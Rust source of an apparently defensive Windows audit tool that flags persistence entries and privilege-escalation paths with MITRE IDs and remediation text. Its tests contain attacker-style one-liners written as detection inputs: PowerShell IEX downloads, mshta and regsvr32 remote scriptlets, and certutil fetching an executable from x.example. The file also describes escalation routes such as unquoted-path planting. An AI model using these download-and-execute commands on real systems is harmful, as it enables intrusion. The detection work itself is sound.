            "Office add-in(s) from other makers load when an Office program starts",
            joined(addins, 15),
            "An add-in is a library the Office program loads into itself every time it starts, with the user's rights and with everything the program can reach: mail, documents, the address book. Conferencing, PDF and document-management products install them; it is also a quiet way to keep code running in a program that is always open. An unsigned one is also listed among the unsigned programs that start by themselves.",
            "Check each against the software that should be on this machine; remove the rest (File > Options > Add-ins in the Office program, or the registry key named in the AUTORUN line).",
            "T1137.006",
            "",
        ));
    }
    let startup: Vec<String> = f.autoruns.iter().filter(|a| a.kind == "office startup file").map(|a| format!("{} in {} [{}]", a.name, a.location, a.scope)).collect();
    if !startup.is_empty() {
        out.push(finding(
            "HF-PERS-OFFICE-STARTUP-FILE",
            Severity::Medium,
            "File(s) in the folders Word or Excel open at every start",
            joined(startup, 15),
            "Word loads every template and add-in in its STARTUP folder, and Excel opens every workbook and add-in in XLSTART, each time the program starts and without asking. Macros in them run with the user's rights. The folders are empty on nearly every machine; a file there is either a deliberate company template or somebody keeping code running.",
            "Open the folder and look at each file (with macros disabled). Remove what nobody put there on purpose.",
            "T1137",
            "",
        ));
    }
    // Shell extensions from other makers: libraries inside Explorer. Common and mostly harmless,
    // so a list; an unsigned one is also among the unsigned programs that start by themselves.
    let shell: Vec<String> = live.iter().filter(|a| a.kind == "shell extension" && a.exists != Some(false) && !a.signer.as_deref().is_some_and(|s| s.starts_with("Microsoft "))).map(|a| format!("{} [{}]: {} ({})", a.name, a.scope, a.target, match (a.signature, a.signer.as_deref()) { ("embedded" | "catalog", Some(s)) => format!("signed by {s}"), (s, _) => s.to_string() })).collect();
    if !shell.is_empty() {
        out.push(finding(
            "HF-PERS-SHELL-EXTENSION",
            Severity::Info,
            "Shell extension(s) from other makers are loaded into Explorer",
            joined(shell, 25),
            "A shell extension is a library Explorer loads into itself: for the marks on icons as soon as Explorer starts, for right-click menus at the first right-click. It runs as the signed-in user in a program that is always open, and an administrator's Explorer loads it too. Archivers, cloud-drive and graphics software install them; it is also a place to keep code running that no startup list shows.",
            "Check each against the software that should be on this machine. An entry of a removed program can be deleted (the AUTORUN line names the key).",
            "T1546",
            "",
        ));
    }
    let scripts: Vec<String> = f.autoruns.iter().filter(|a| a.kind == "logon script").map(show).collect();
    if !scripts.is_empty() {
        out.push(finding(
            "HF-PERS-LOGON-SCRIPT",
            Severity::Medium,
            "A user's registry names a script to run at every sign-in",
            joined(scripts, 10),
            "The value UserInitMprLogonScript in a user's own registry is run at each sign-in of that user. It needs no administrator rights to set, is on no list a user looks at, and almost nothing legitimate uses it (domain logon scripts are set elsewhere).",
            "Read what it runs. Delete the value (HKCU\\Environment\\UserInitMprLogonScript) unless somebody can say what it is for.",
            "T1037.001",
            "",
        ));
    }
    let savers: Vec<String> = f.autoruns.iter().filter(|a| a.kind == "screensaver" && a.exists != Some(false) && (!windows_signed(a.signature, a.signer.as_deref()) || user_writable_place(&a.target))).map(|a| format!("{} ({}{})", show(a), a.signature, if a.enabled { "" } else { "; the screensaver is switched off at present" })).collect();
    if !savers.is_empty() {
        out.push(finding(
            "HF-PERS-SCREENSAVER",
            Severity::Medium,
            "A user's screensaver is a program that is not part of Windows",
            joined(savers, 10),
            "A screensaver is an ordinary program that Windows starts by itself when the user has been idle. Pointing the setting at another program is a known way to have it run again and again without a startup entry.",
            "Check the file; set the screensaver back to one of Windows' own or to none.",
            "T1546.002",
            "",
        ));
    }
    let wmi: Vec<String> = f.autoruns.iter().filter(|a| a.kind == "wmi subscription").map(show).collect();
    if !wmi.is_empty() {
        out.push(finding(
            "HF-PERS-WMI-SUBSCRIPTION",
            Severity::High,
            "WMI is set to run a command or script when an event happens",
            joined(wmi, 10),
            "A WMI event consumer runs as SYSTEM, has no file in any startup place and no entry on any list a user looks at. A few management products use it; so does malware that wants to survive cleanup.",
            "Identify the product behind it or remove it (the __EventFilter, the consumer and their __FilterToConsumerBinding in root\\subscription).",
            "T1546.003",
            "",
        ));
    }
    // A task that signs in with a stored password: the password is on this machine.
    let stored: Vec<(bool, String)> = f.autoruns.iter().filter(|a| a.kind == "scheduled task" && a.stored_password).map(|a| (crate::identity::listed(&f.privileged, a.account.rsplit_once('\\').map_or("", |x| x.0), a.account.rsplit('\\').next().unwrap_or(&a.account), None) || f.privileged.iter().any(|p| p.eq_ignore_ascii_case(&a.account)), format!("{} runs as {}{}", a.name, if a.account.is_empty() { "(account not named)" } else { &a.account }, if a.enabled { "" } else { " (the task is switched off; the password is still stored)" }))).collect();
    if !stored.is_empty() {
        let mut items: Vec<String> = stored.iter().map(|s| if s.0 { format!("{} [on your privileged list]", s.1) } else { s.1.clone() }).collect();
        items.sort();
        items.dedup();
        out.push(finding(
            "HF-PERS-TASK-STORED-PASSWORD",
            if stored.iter().any(|s| s.0) { Severity::High } else { Severity::Low },
            "Scheduled task(s) run with an account's stored password",
            joined(items, 15),
            "For a task set to run whether the user is signed in or not, Windows keeps the account's password on this machine so it can sign in by itself. An administrator of this machine, or an intruder who becomes one, can read that password back and use the account anywhere it is valid.",
            "Run the task as SYSTEM, a service account limited to this machine, or a group managed service account; or change it to run only when the user is signed in. Then change the account's password.",
            "T1053.005",
            "",
        ));
    }
    let odd: Vec<String> = live.iter().filter_map(|a| Some(suspicious(&a.command)).filter(|r| !r.is_empty()).map(|r| format!("{} ({})", show(a), r.join("; ")))).collect();
    if !odd.is_empty() {
        out.push(finding(
            "HF-PERS-SUSPICIOUS-COMMAND",
            Severity::High,
            "Something that starts by itself runs a command built the way attackers build them",
            joined(odd, 10),
            "Installers register a program file. Encoded PowerShell, a download at every start, or a Windows launcher pointed at script or a web address is how a foothold is kept without leaving a program file to find.",
            "Read the command (decode it if it is encoded) before deciding; remove the entry if nobody can say what it is for.",
            "T1059",
            "",
        ));
    }
    // The ways up, by what makes them one. Each also appears as a short ESC line in the summary.
    let steps = escalations(f);
    let usable = |s: &&Step| !s.who.iter().all(|w| f.nobody.iter().any(|n| n.eq_ignore_ascii_case(crate::escalate::sid_of(w))));
    let by = |via: &[&str]| -> Vec<String> { steps.iter().filter(usable).filter(|s| via.contains(&s.via)).map(|s| format!("{} (by {}; they become {})", s.object, s.who.join(", "), s.becomes)).collect() };
    let writable = by(&["the program file can be replaced"]);
    if !writable.is_empty() {
        // Open only to accounts that are administrators already: a skipped prompt, not a way up.
        let is_admin = |w: &String| { let sid = crate::escalate::sid_of(w); sid == "S-1-5-32-544" || f.admins.iter().any(|a| a.eq_ignore_ascii_case(sid)) };
        let admins_only = steps.iter().filter(usable).filter(|s| s.via == "the program file can be replaced").all(|s| s.who.iter().all(is_admin));
        out.push(finding(
            "HF-PERS-TARGET-WRITABLE",
            if admins_only { Severity::Medium } else { Severity::High },
            if admins_only { "A program that starts by itself for the whole machine can be changed by an administrator's account without the elevation prompt" } else { "A program that starts by itself for the whole machine can be changed by users without administrator rights" },
            joined(writable, 10),
            "Whoever can write the file decides what runs the next time it starts: as SYSTEM for a service, as whoever signs in for a Run key. It is the plainest way from a normal account to control of the machine.",
            "Correct the file's and folder's permissions (only administrators and SYSTEM may change them), or move the program to Program Files.",
            "T1574.010",
            "",
        ));
    }
    let config = by(&["the service's settings can be changed"]);
    if !config.is_empty() {
        out.push(finding(
            "HF-PERS-SERVICE-SETTINGS-WRITABLE",
            Severity::High,
            "A service's settings can be changed by users without administrator rights",
            joined(config, 10),
            "Whoever may change a service's settings can point it at any program and have that run as the service's account, usually SYSTEM.",
            "Correct the service's permissions (sc sdset) and its registry key's, so only administrators and SYSTEM can change them.",
            "T1574.011",
            "",
        ));
    }
    let unquoted_real = by(&["path without quotes: an earlier program name can be created"]);
    if !unquoted_real.is_empty() {
        out.push(finding(
            "HF-PERS-UNQUOTED-PATH-PLANTABLE",
            Severity::High,
            "A service path without quotes can be used: an earlier program name can be created",
            joined(unquoted_real, 10),
            "Windows tries each prefix of the path as a program first. Here somebody below administrator level can create the file at one of those prefixes, and the service runs it.",
            "Quote the service's ImagePath; correct the folder's permissions.",
            "T1574.009",
            "",
        ));
    }
    let places = by(&["can add a program that starts for everybody"]);
    if !places.is_empty() {
        out.push(finding(
            "HF-PERS-AUTORUN-PLACE-WRITABLE",
            Severity::High,
            "A place that starts programs for every user can be written to without administrator rights",
            joined(places, 10),
            "What is put there runs as each user who signs in, administrators included.",
            "Restore the default permissions of the key or folder.",
            "T1547.001",
            "",
        ));
    }
    let plantable = by(&["the program is missing and its folder is writable"]);
    if !plantable.is_empty() {
        out.push(finding(
            "HF-PERS-MISSING-PLANTABLE",
            Severity::Medium,
            "An entry that starts by itself names a missing file in a folder users can write to",
            joined(plantable, 10),
            "The entry is still there and still fires. Whoever can write to the folder can supply the file.",
            "Remove the leftover entry.",
            "T1574.010",
            "",
        ));
    }
    let beside = by(&["a library can be put next to the program (its folder is writable)"]);
    if !beside.is_empty() {
        out.push(finding(
            "HF-PERS-FOLDER-WRITABLE",
            Severity::Medium,
            "The folder of a program that starts by itself for the whole machine is writable by users",
            joined(beside, 10),
            "The program file itself is protected, but a file can be put beside it. A program loads libraries from its own folder first, so a library of the right name there runs inside it.",
            "Correct the folder's permissions.",
            "T1574.001",
            "",
        ));
    }
    // The system libraries and the screensaver have findings of their own above.
    let unsigned: Vec<String> = live.iter().filter(|a| a.exists == Some(true) && matches!(a.signature, "unsigned" | "untrusted") && a.kind != "screensaver" && !SYSTEM_LIBRARIES.iter().any(|l| l.0 == a.kind)).map(|a| format!("{} ({})", show(a), a.signature)).collect();
    if !unsigned.is_empty() {
        out.push(finding(
            "HF-PERS-UNSIGNED",
            Severity::Medium,
            "Program(s) that start by themselves and have no trusted signature",
            joined(unsigned, 15),
            "Nothing vouches for who made the file or that it is unchanged. Small tools and a user's own scripts look like this; so does most malware.",
            "Identify each; the AUTORUN lines give the path to look at.",
            "T1547.001",
            "",
        ));
    }
    let unquoted: Vec<String> = f.autoruns.iter().filter(|a| a.kind == "service" && unquoted_with_spaces(&a.command)).map(|a| format!("{} [{}] {}", a.name, a.account, a.command)).collect();
    if !unquoted.is_empty() {
        let mut u = unquoted;
        u.sort();
        out.push(finding(
            "HF-PERS-UNQUOTED-SERVICE-PATH",
            Severity::Low,
            "Service path(s) with spaces and no quotes",
            u.into_iter().take(8).collect::<Vec<_>>().join("; "),
            "Windows tries each prefix of such a path as a program first (C:\\Program.exe, C:\\Program Files\\Some.exe ...). Where a user can create a file at one of those prefixes, the service runs it.",
            "Quote the ImagePath or update the program.",
            "T1574.009",
            "unquoted_service_paths",
        ));
    }
    let gone: Vec<String> = live.iter().filter(|a| a.exists == Some(false) && a.folder_writers.is_empty()).map(|a| format!("{} {} -> {}", a.kind, a.name, a.target)).collect();
    if !gone.is_empty() {
        out.push(finding(
            "HF-PERS-TARGET-MISSING",
            Severity::Info,
            "Entries that start by themselves and name a file that is not there",
            joined(gone, 15),
            "Leftovers of removed software. Harmless where only administrators can put the file back.",
            "Remove the entries to keep the lists true.",
            "",
            "",
        ));
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn command_lines() {
        let s = |c: &str| split_command(c);
        assert_eq!(s(r#""C:\Program Files\Vendor\agent.exe" --service"#), (r"C:\Program Files\Vendor\agent.exe".to_string(), "--service".to_string()));
        assert_eq!(s(r"C:\Program Files\Vendor\agent.exe -k run"), (r"C:\Program Files\Vendor\agent.exe".to_string(), "-k run".to_string()));
        assert_eq!(s(r"C:\WINDOWS\system32\svchost.exe -k netsvcs -p"), (r"C:\WINDOWS\system32\svchost.exe".to_string(), "-k netsvcs -p".to_string()));
        assert_eq!(s(r"rundll32.exe C:\Users\ann\x.dll,Start"), ("rundll32.exe".to_string(), r"C:\Users\ann\x.dll,Start".to_string()));
        assert_eq!(s("SecurityHealthSystray.exe"), ("SecurityHealthSystray.exe".to_string(), String::new()));
        assert_eq!(s("oddtool -x"), ("oddtool".to_string(), "-x".to_string()));
        assert_eq!(s(r"C:\a.exe.config.exe /q"), (r"C:\a.exe.config.exe".to_string(), "/q".to_string()));

        assert_eq!(payload(r"rundll32.exe C:\Users\ann\x.dll,Start").as_deref(), Some(r"C:\Users\ann\x.dll"));
        assert_eq!(payload(r#"C:\Windows\System32\rundll32.exe "C:\Program Files\V\v.dll",Run"#).as_deref(), Some(r"C:\Program Files\V\v.dll"));
        assert_eq!(payload(r"regsvr32 /s /n C:\x\y.dll").as_deref(), Some(r"C:\x\y.dll"));
        assert_eq!(payload(r"wscript.exe //B C:\Users\Public\run.vbs").as_deref(), Some(r"C:\Users\Public\run.vbs"));
        assert_eq!(payload(r"powershell.exe -NoProfile -File C:\scripts\task.ps1 -x").as_deref(), Some(r"C:\scripts\task.ps1"));
        assert_eq!(payload(r#"cmd.exe /c "C:\tools\start.bat" now"#).as_deref(), Some(r"C:\tools\start.bat"));
        assert_eq!(payload(r"C:\Program Files\Vendor\agent.exe -k run"), None);
        assert_eq!(payload("powershell.exe -enc AAAA"), None);
    }

    #[test]
    fn what_looks_like_an_attackers_command() {
        assert!(suspicious(r#""C:\Program Files\Vendor\agent.exe" --service"#).is_empty());
        assert!(suspicious(r"powershell.exe -NoProfile -File C:\scripts\backup.ps1").is_empty());
        assert_eq!(suspicious("powershell -w hidden -enc SQBFAFgA"), ["PowerShell given its commands in encoded form", "hidden PowerShell window"]);
        assert_eq!(suspicious("powershell -c \"IEX (New-Object Net.WebClient).DownloadString('http://x.example/a')\""), ["fetches something from the network when it starts", "runs text as code (Invoke-Expression)"]);
        assert_eq!(suspicious("mshta.exe javascript:a=GetObject('script:https://x.example/s.sct')"), ["a Windows launcher pointed at script or a web address"]);
        assert_eq!(suspicious("regsvr32 /s /n /u /i:http://x.example/a.sct scrobj.dll"), ["regsvr32 used to run a script from elsewhere"]);
        assert_eq!(suspicious("certutil -urlcache -f http://x.example/a.exe a.exe"), ["fetches something from the network when it starts"]);
        assert!(unquoted_with_spaces(r"C:\Program Files\Vendor\agent.exe -k") && unquoted_with_spaces(r"D:\My Tools\svc.exe"));
        assert!(!unquoted_with_spaces(r#""C:\Program Files\Vendor\agent.exe" -k"#) && !unquoted_with_spaces(r"C:\Windows\System32\my svc.exe") && !unquoted_with_spaces(r"C:\Tools\svc.exe -k two words") && !unquoted_with_spaces(r"\SystemRoot\x y.exe"));
        assert!(user_writable_place(r"C:\Users\ann\AppData\Roaming\x.exe") && user_writable_place(r"C:\ProgramData\x.exe") && !user_writable_place(r"C:\ProgramData\Vendor\x.exe") && !user_writable_place(r"C:\Program Files\V\x.exe"));
    }

    #[test]
    fn a_users_registry_replacing_a_machine_class() {
        let c = |target: &str, machine: &str| ComOverride { scope: "user S-1-5-21-1-2-3-1001".into(), clsid: "{0358B920-0AC7-461F-98F4-58E32CD89148}".into(), target: target.into(), machine_target: machine.into(), exists: Some(true) };
        let same = Facts { com: vec![c(r"C:\Windows\System32\x.dll", r"c:\windows\system32\X.DLL")], ..Default::default() };
        assert!(!judge(&same).iter().any(|x| x.id == "HF-PERS-COM-OVERRIDE"));
        let other = Facts { com: vec![c(r"C:\Users\ann\AppData\Roaming\u.dll", r"C:\Windows\System32\x.dll")], ..Default::default() };
        let got = judge(&other);
        let hit = got.iter().find(|x| x.id == "HF-PERS-COM-OVERRIDE").expect("the finding");
        assert!(hit.severity == Severity::Medium && hit.evidence.contains(r"u.dll (the machine's entry: C:\Windows\System32\x.dll)"), "{}", hit.evidence);
    }

    #[test]
    fn ways_up_from_things_that_start_by_themselves() {
        assert_eq!(unquoted_candidates(r"C:\Program Files\My App\svc.exe -k"), [r"C:\Program.exe", r"C:\Program Files\My.exe"]);
        assert!(unquoted_candidates(r#""C:\Program Files\My App\svc.exe""#).is_empty() && unquoted_candidates(r"C:\Tools\svc.exe").is_empty());
        let users = vec!["BUILTIN\\Users (S-1-5-32-545)".to_string()];
        let mut svc = run("service", "Svc", "machine", r"C:\Program Files\My App\svc.exe", r"C:\Program Files\My App\svc.exe");
        svc.account = "LocalSystem".into();
        (svc.entry_writers, svc.folder_writers, svc.plantable_prefixes) = (users.clone(), users.clone(), vec![(r"C:\Program Files\My.exe".into(), users.clone())]);
        // A task that runs as bob, with a file bob can change, and a user's own Run entry: no way up.
        let mut own = run("scheduled task", r"\\Mine", "machine", r"C:\Users\bob\t.exe", r"C:\Users\bob\t.exe");
        (own.account, own.writers) = ("PC\\bob".into(), vec!["PC\\bob (S-1-5-21-1-2-3-1002)".into()]);
        let mut mine = run("run key", "Mine", "user S-1-5-21-1-2-3-1002", r"C:\Users\bob\r.exe", r"C:\Users\bob\r.exe");
        mine.writers = vec!["PC\\bob (S-1-5-21-1-2-3-1002)".into()];
        let mut hklm = run("run key", "Tray", "machine", r"C:\Tools\tray.exe", r"C:\Tools\tray.exe");
        hklm.writers = users.clone();
        let f = Facts { autoruns: vec![svc, own, mine, hklm], places: vec![Place { what: "Run key", location: r"HKLM\...\Run".into(), writers: users.clone() }, Place { what: "Startup folder", location: "x".into(), writers: vec![] }], ..Default::default() };
        // Open only to a group nobody is in: still a step, no finding.
        let mut idle = Facts { autoruns: vec![f.autoruns[0].clone()], nobody: vec!["S-1-5-32-545".into()], ..Default::default() };
        assert!(!escalations(&idle).is_empty() && !judge(&idle).iter().any(|x| x.id == "HF-PERS-SERVICE-SETTINGS-WRITABLE"));
        idle.nobody.clear();
        assert!(judge(&idle).iter().any(|x| x.id == "HF-PERS-SERVICE-SETTINGS-WRITABLE"));
        // The same file writable only by an account that is an administrator: one step lower.
        let mut own = Facts { autoruns: vec![f.autoruns[3].clone()], ..Default::default() };
        own.autoruns[0].writers = vec!["PC\\ann (S-1-5-21-1-2-3-1001)".into()];
        assert_eq!(judge(&own).iter().find(|x| x.id == "HF-PERS-TARGET-WRITABLE").map(|x| x.severity), Some(Severity::High));
        own.admins = vec!["S-1-5-21-1-2-3-1001".into()];
        let hit = judge(&own).into_iter().find(|x| x.id == "HF-PERS-TARGET-WRITABLE").unwrap();
        assert!(hit.severity == Severity::Medium && hit.title.ends_with("by an administrator's account without the elevation prompt"), "{}", hit.title);
        // A task's own file is not a way up.
        let mut task = run("scheduled task", r"\\T", "machine", r"C:\Program Files\V\u.exe", r"C:\Program Files\V\u.exe");
        (task.account, task.entry_writers) = ("S-1-5-18".into(), users.clone());
        assert!(escalations(&Facts { autoruns: vec![task], ..Default::default() }).is_empty());
        let got: Vec<(String, &str, String, &str)> = escalations(&f).into_iter().map(|s| (s.becomes, s.via, s.object, s.when)).collect();
        assert_eq!(got, [
            ("SYSTEM".to_string(), "the service's settings can be changed", "service Svc".to_string(), "when the service next starts"),
            ("SYSTEM".to_string(), "a library can be put next to the program (its folder is writable)", r"service Svc: C:\Program Files\My App\svc.exe".to_string(), "when the service next starts"),
            ("SYSTEM".to_string(), "path without quotes: an earlier program name can be created", r"service Svc: C:\Program Files\My.exe".to_string(), "when the service next starts"),
            ("whoever signs in next (administrators included)".to_string(), "the program file can be replaced", r"run key Tray: C:\Tools\tray.exe".to_string(), "at the next sign-in"),
            ("whoever signs in next (administrators included)".to_string(), "can add a program that starts for everybody", r"Run key: HKLM\...\Run".to_string(), "at the next sign-in"),
        ]);
        let ids: Vec<_> = judge(&f).into_iter().map(|x| (x.id, x.severity)).collect();
        assert_eq!(ids, [
            ("HF-PERS-TARGET-WRITABLE", Severity::High),
            ("HF-PERS-SERVICE-SETTINGS-WRITABLE", Severity::High),
            ("HF-PERS-UNQUOTED-PATH-PLANTABLE", Severity::High),
            ("HF-PERS-AUTORUN-PLACE-WRITABLE", Severity::High),
            ("HF-PERS-FOLDER-WRITABLE", Severity::Medium),
            ("HF-PERS-UNQUOTED-SERVICE-PATH", Severity::Low),
        ]);
    }

    #[test]
    fn task_files() {
        let xml = r#"<?xml version="1.0" encoding="UTF-16"?>
<Task version="1.4" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
  <RegistrationInfo><Author>PC\ann</Author><URI>\Updater</URI></RegistrationInfo>
  <Triggers><LogonTrigger><Enabled>true</Enabled><UserId>PC\bob</UserId></LogonTrigger></Triggers>
  <Principals><Principal id="Author"><UserId>S-1-5-18</UserId><RunLevel>HighestAvailable</RunLevel></Principal></Principals>
  <Settings><Enabled>false</Enabled><Hidden>true</Hidden></Settings>
  <Actions Context="Author">
    <Exec><Command>"C:\Program Files\V\up.exe"</Command><Arguments>/silent &amp; /a "b"</Arguments></Exec>
    <Exec><Command>powershell.exe</Command></Exec>
    <ComHandler><ClassId>{0}</ClassId></ComHandler>
  </Actions>
</Task>"#;
        let t = parse_task(xml);
        assert_eq!(t.actions, [(r#""C:\Program Files\V\up.exe""#.to_string(), r#"/silent & /a "b""#.to_string()), ("powershell.exe".to_string(), String::new())]);
        assert_eq!((t.user.as_str(), t.author.as_str(), t.enabled, t.hidden, t.com_actions), ("S-1-5-18", r"PC\ann", false, true, 1));
        // A file with nothing in it that is looked for: an enabled task with no actions, not a panic.
        assert_eq!((t.triggers.as_slice(), t.logon_type.as_str(), t.highest), (&["at sign-in"][..], "", true));
        // A task that runs whether its user is signed in or not: the file says the password is stored.
        let stored = parse_task("<Task><Triggers><BootTrigger><Enabled>true</Enabled></BootTrigger><CalendarTrigger><ScheduleByDay><DaysInterval>1</DaysInterval></ScheduleByDay></CalendarTrigger><EventTrigger><Subscription>x</Subscription></EventTrigger></Triggers><Principals><Principal id=\"Author\"><UserId>CORP\\svc-backup</UserId><LogonType>Password</LogonType><RunLevel>LeastPrivilege</RunLevel></Principal></Principals><Actions><Exec><Command>C:\\Tools\\b.exe</Command></Exec></Actions></Task>");
        assert_eq!((stored.triggers.as_slice(), stored.logon_type.as_str(), stored.highest, stored.user.as_str()), (&["at startup", "on a schedule", "when an event is logged"][..], "Password", false, r"CORP\svc-backup"));
        let task = |name: &str, account: &str, stored_password: bool, enabled: bool| Autorun { kind: "scheduled task", name: name.into(), scope: "machine".into(), account: account.into(), command: r"C:\Tools\b.exe".into(), target: r"C:\Tools\b.exe".into(), exists: Some(true), signature: "embedded", signer: Some("Vendor Inc".into()), enabled, stored_password, ..Default::default() };
        let with = Facts { autoruns: vec![task(r"\Backup", r"CORP\svc-backup", true, true), task(r"\Old", r"PC\ann", true, false), task(r"\Own", "S-1-5-18", false, true)], ..Default::default() };
        let found = judge(&with);
        assert_eq!(found.iter().map(|x| (x.id, x.severity, x.evidence.as_str())).collect::<Vec<_>>(), [("HF-PERS-TASK-STORED-PASSWORD", Severity::Low, r"\Backup runs as CORP\svc-backup | \Old runs as PC\ann (the task is switched off; the password is still stored)")]);
        // The same task, the account on the defender's privileged list: High, and said.
        let listed = judge(&Facts { privileged: vec![r"corp\SVC-backup".into()], ..with });
        assert_eq!((listed[0].severity, listed[0].evidence.contains(r"\Backup runs as CORP\svc-backup [on your privileged list]")), (Severity::High, true));
        assert_eq!(parse_task("<Task></Task>"), Task { enabled: true, ..Default::default() });
        assert_eq!(parse_task("<Principals><Principal><GroupId>S-1-5-32-545</GroupId></Principal></Principals>").user, "S-1-5-32-545");
    }

    fn run(kind: &'static str, name: &str, scope: &str, command: &str, target: &str) -> Autorun {
        Autorun { kind, name: name.into(), scope: scope.into(), command: command.into(), target: target.into(), exists: Some(true), signature: "embedded", signer: Some("Vendor Inc".into()), enabled: true, ..Default::default() }
    }

    #[test]
    fn an_ordinary_machine_has_no_findings() {
        let f = Facts {
            autoruns: vec![
                run("service", "VendorSvc", "machine", r#""C:\Program Files\Vendor\svc.exe""#, r"C:\Program Files\Vendor\svc.exe"),
                run("run key", "OneDrive", "user S-1-5-21-1-2-3-1001", r#""C:\Users\ann\AppData\Local\Microsoft\OneDrive\OneDrive.exe" /background"#, r"C:\Users\ann\AppData\Local\Microsoft\OneDrive\OneDrive.exe"),
            ],
            hooks: vec![Hook { what: "Winlogon Shell", location: "x".into(), value: "explorer.exe".into(), normal: "explorer.exe", odd: false }],
            out_of_time: false,
            ..Default::default()
        };
        assert!(judge(&f).is_empty());
    }

    #[test]
    fn what_is_pointed_out() {
        let mut svc = run("service", "OpenSvc", "machine", r"C:\Tools Dir\svc.exe -run", r"C:\Tools Dir\svc.exe");
        (svc.account, svc.writers) = ("LocalSystem".into(), vec!["BUILTIN\\Users".into()]);
        let mut gone = run("run key", "Old", "machine", r"C:\Old\old.exe", r"C:\Old\old.exe");
        gone.exists = Some(false);
        let mut plant = run("scheduled task", r"\Upd", "machine", r"C:\Users\Public\u.exe", r"C:\Users\Public\u.exe");
        (plant.exists, plant.folder_writers) = (Some(false), vec!["BUILTIN\\Users".into()]);
        let mut raw = run("startup folder", "tool.exe", "user S-1-5-21-1-2-3-1001", r"C:\Users\ann\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\tool.exe", r"C:\Users\ann\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\tool.exe");
        (raw.signature, raw.signer, raw.writers) = ("unsigned", None, vec!["PC\\ann".into()]); // the user's own file in the user's own folder: not a way up
        // A task that runs as ann, starting a program ann can change: ann gains nothing by it.
        let mut own = run("scheduled task", r"\UserUpdater", "machine", r"C:\Users\ann\AppData\Local\U\u.exe", r"C:\Users\ann\AppData\Local\U\u.exe");
        (own.account, own.writers) = ("PC\\ann".into(), vec!["PC\\ann (S-1-5-21-1-2-3-1001)".into()]);
        let mut own_by_sid = own.clone();
        (own_by_sid.name, own_by_sid.account) = (r"\UserUpdater2".into(), "S-1-5-21-1-2-3-1001".into());
        let mut off = run("scheduled task", r"\Disabled", "machine", "powershell -enc AAAA", "powershell.exe");
        off.enabled = false;
        let f = Facts {
            autoruns: vec![
                svc,
                gone,
                plant,
                raw,
                own,
                own_by_sid,
                off,
                run("run key", "Updater", "machine", "powershell -w hidden -enc SQBFAFgA", r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"),
                run("wmi subscription", "Evil", "machine", "cmd /c C:\\x.bat", ""),
            ],
            hooks: vec![Hook { what: "Winlogon Userinit", location: r"HKLM\...\Winlogon".into(), value: r"C:\Windows\system32\userinit.exe,C:\x.exe".into(), normal: "userinit.exe alone", odd: true }],
            out_of_time: false,
            ..Default::default()
        };
        let got: Vec<_> = judge(&f).into_iter().map(|x| (x.id, x.severity, x.evidence, x.shared)).collect();
        let ids: Vec<_> = got.iter().map(|g| (g.0, g.1)).collect();
        assert_eq!(ids, [
            ("HF-PERS-HOOK", Severity::High),
            ("HF-PERS-WMI-SUBSCRIPTION", Severity::High),
            ("HF-PERS-SUSPICIOUS-COMMAND", Severity::High),
            ("HF-PERS-TARGET-WRITABLE", Severity::High),
            ("HF-PERS-MISSING-PLANTABLE", Severity::Medium),
            ("HF-PERS-UNSIGNED", Severity::Medium),
            ("HF-PERS-UNQUOTED-SERVICE-PATH", Severity::Low),
            ("HF-PERS-TARGET-MISSING", Severity::Info),
        ]);
        assert_eq!(got[0].2, r"Winlogon Userinit: C:\Windows\system32\userinit.exe,C:\x.exe (normally userinit.exe alone) in HKLM\...\Winlogon");
        assert_eq!(got[2].2, "run key Updater [machine]: powershell -w hidden -enc SQBFAFgA -> C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe (PowerShell given its commands in encoded form; hidden PowerShell window)");
        assert_eq!(got[3].2, r"service OpenSvc: C:\Tools Dir\svc.exe (by BUILTIN\Users; they become SYSTEM)");
        assert_eq!((got[6].2.as_str(), got[6].3), (r"OpenSvc [LocalSystem] C:\Tools Dir\svc.exe -run", "unquoted_service_paths"));
        assert_eq!(got[7].2, r"run key Old -> C:\Old\old.exe");
        assert!(windows_signed("catalog", Some("Microsoft Windows")) && !windows_signed("embedded", Some("Microsoft Windows Hardware Compatibility Publisher")) && !windows_signed("unsigned", None));
    }

    /// A shortcut file built by hand from the documented layout: header, optional location
    /// block, optional arguments, optional extra blocks.
    fn shortcut_bytes(flags: u32, link_info: &[u8], arguments: Option<&str>, extra: &[u8]) -> Vec<u8> {
        let mut b = vec![0x4C, 0, 0, 0, 0x01, 0x14, 0x02, 0, 0, 0, 0, 0, 0xC0, 0, 0, 0, 0, 0, 0, 0x46];
        b.extend(flags.to_le_bytes());
        b.resize(76, 0);
        b.extend(link_info);
        if let Some(a) = arguments {
            let units: Vec<u16> = a.encode_utf16().collect();
            b.extend((units.len() as u16).to_le_bytes());
            b.extend(units.iter().flat_map(|u| u.to_le_bytes()));
        }
        b.extend(extra);
        b.extend([0, 0, 0, 0]);
        b
    }

    fn local_info(base: &str) -> Vec<u8> {
        // Header of 28 bytes, a 17-byte volume block, the base path, an empty suffix.
        let base_at = 28 + 17;
        let suffix_at = base_at + base.len() + 1;
        let mut i = Vec::new();
        for v in [(suffix_at + 1) as u32, 28, 1, 28, base_at as u32, 0, suffix_at as u32] {
            i.extend(v.to_le_bytes());
        }
        i.extend([17, 0, 0, 0, 3, 0, 0, 0, 0, 0, 0, 0, 16, 0, 0, 0, 0]);
        i.extend(base.bytes());
        i.extend([0, 0]);
        i
    }

    #[test]
    fn shortcuts_are_read() {
        // A program on a local drive, given arguments: the commonest kind, and the one to worry about.
        let local = shortcut_bytes(0x02 | 0x20 | 0x80, &local_info(r"C:\Tools\run.exe"), Some("-enc AAAA"), &[]);
        let got = parse_shortcut(&local).expect("a shortcut");
        assert_eq!(got, Shortcut { target: r"C:\Tools\run.exe".into(), arguments: "-enc AAAA".into(), installer: false });
        assert_eq!(got.command(), r#""C:\Tools\run.exe" -enc AAAA"#);
        assert_eq!(parse_shortcut(&shortcut_bytes(0x02 | 0x80, &local_info(r"C:\a b\x.exe"), None, &[])).unwrap().command(), r"C:\a b\x.exe");
        // A file on a share: the share's name and the path under it.
        let mut net = Vec::new();
        let share = br"\\srv\tools";
        for v in [(28 + 20 + share.len() + 1 + 9) as u32, 28, 2, 0, 0, 28, (28 + 20 + share.len() + 1) as u32] {
            net.extend(v.to_le_bytes());
        }
        for v in [(20 + share.len() + 1) as u32, 2, 20, 0, 0x20000] {
